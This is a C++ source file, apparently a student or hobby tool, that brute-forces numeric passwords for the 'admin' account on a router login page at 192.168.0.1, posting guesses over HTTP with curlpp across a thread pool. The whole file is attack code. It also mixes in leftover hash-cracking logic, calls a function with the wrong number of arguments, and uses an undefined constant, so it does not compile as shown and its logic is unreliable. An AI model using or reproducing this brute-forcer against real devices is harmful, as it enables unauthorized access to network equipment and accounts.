#include <iostream>
#include <vector>
#include <string>
#include <math.h>
#include <chrono>
#include <atomic>
#include <sstream>

#include <curlpp/cURLpp.hpp>
#include <curlpp/Easy.hpp>
#include <curlpp/Options.hpp>
#include <curlpp/Exception.hpp>
#include <curlpp/Infos.hpp>

#include "3_ThreadPool/threadpool.h"

using namespace std;

const char *alphabet = "abcdefghigklmnopqrstuvwxyz1234567890";
const int alphabet_sz = 36;

void get_combinations(vector<string> *out_combinations, int min_number,
                      int max_number, int max_length)
{
    string tmp;
    size_t sz_tmp;
    
    if (min_number > 0) {
        max_number -= min_number;
    }
    // dumb method to determine number of doubles (with/without forwarding zeros)
    // TODO: exclude upper numbers !
    out_combinations->reserve((max_number-min_number)*2);

    for (int i = min_number; i < max_number; i++) {
        tmp = to_string(i);

        out_combinations->push_back(tmp);
        sz_tmp = tmp.size();
        if (sz_tmp < max_length) {
            int num_zeros = max_length - sz_tmp;
            string zeros = string(num_zeros, '0');
            out_combinations->push_back(zeros+tmp);
        }
    }
}

inline int check_password(const string &password) {
    // std::ostringstream os;
    int need = 200;

    try {
        curlpp::Easy request;

        request.setOpt(new curlpp::options::Url("http://192.168.0.1/login.asp")); 

        {
            curlpp::Forms formParts;
            formParts.push_back(new curlpp::FormParts::Content("username", "admin"));
            formParts.push_back(new curlpp::FormParts::Content("password", password));
            
            request.setOpt(new curlpp::options::HttpPost(formParts)); 
        }
        // пищем ответ в os
        // request.setOpt(new curlpp::options::WriteStream(&os));

        request.perform();

        if (need == curlpp::infos::ResponseCode::get(request)) {
            cout << "Founded password: " << password << endl;
            return 0;
        }
    } catch (const curlpp::LogicError &e) {
        std::cout << "LogicError: " << e.what() << std::endl;
        return -1;
    } catch (const curlpp::RuntimeError &e) {
        std::cout << "RuntimeError: " << e.what() << std::endl;
        return -1;
    }
    return 1;
}

int crack_chunk(string hashed_password, int start_range, int end_range, int max_length) {
    int rc = 0;
    vector<string> combinations_of_chunk;
    string hashed_combination;
    get_combinations(&combinations_of_chunk, start_range, end_range, max_length);

    for (const auto &combination : combinations_of_chunk) {
        if (check_password(hashed_combination, hashed_password)) {
            rc = true;
            cout << "password is: \"" << combination << "\" !" << endl;
            break;
        }
    }

    return rc;
}

int main(void) {
    string hashed_password = "03ac674216f3e15c761ee1a5e255f067953623c8b388b4459e13f978d7c846f4";
    uint32_t num_cpu = thread::hardware_concurrency();
    int max_number = pow(10, MAX_PASSWORD_LENGTH) - 1;
    int range_iter = max_number / num_cpu;
    int remainder = max_number % num_cpu;
    int task_remainder = remainder * num_cpu;
    int start_range = 0;
    int end_range = range_iter;

    auto start = chrono::high_resolution_clock::now();
    ThreadPool thrpool(num_cpu, true);

    for (int i = 0; i < num_cpu-1; i++) {
        thrpool.submitTask(make_task(crack_chunk, hashed_password, start_range, end_range, MAX_PASSWORD_LENGTH));
        start_range = end_range;
        end_range += range_iter;
    }
    thrpool.submitTask(make_task(crack_chunk, hashed_password, start_range, end_range+task_remainder+1, MAX_PASSWORD_LENGTH));

    // wait until tasks exist or until threads stop executing
    while (thrpool.anyTaskExists() && thrpool.threadsInProgress()) {
        this_thread::sleep_for(chrono::milliseconds(300));
    }
    auto end = chrono::high_resolution_clock::now();

    auto diff = end - start;
    cout << "Execution of crack_password estimate: " <<
        chrono::duration_cast<chrono::milliseconds>(diff).count() << " ms" << endl;

    return EXIT_SUCCESS;
}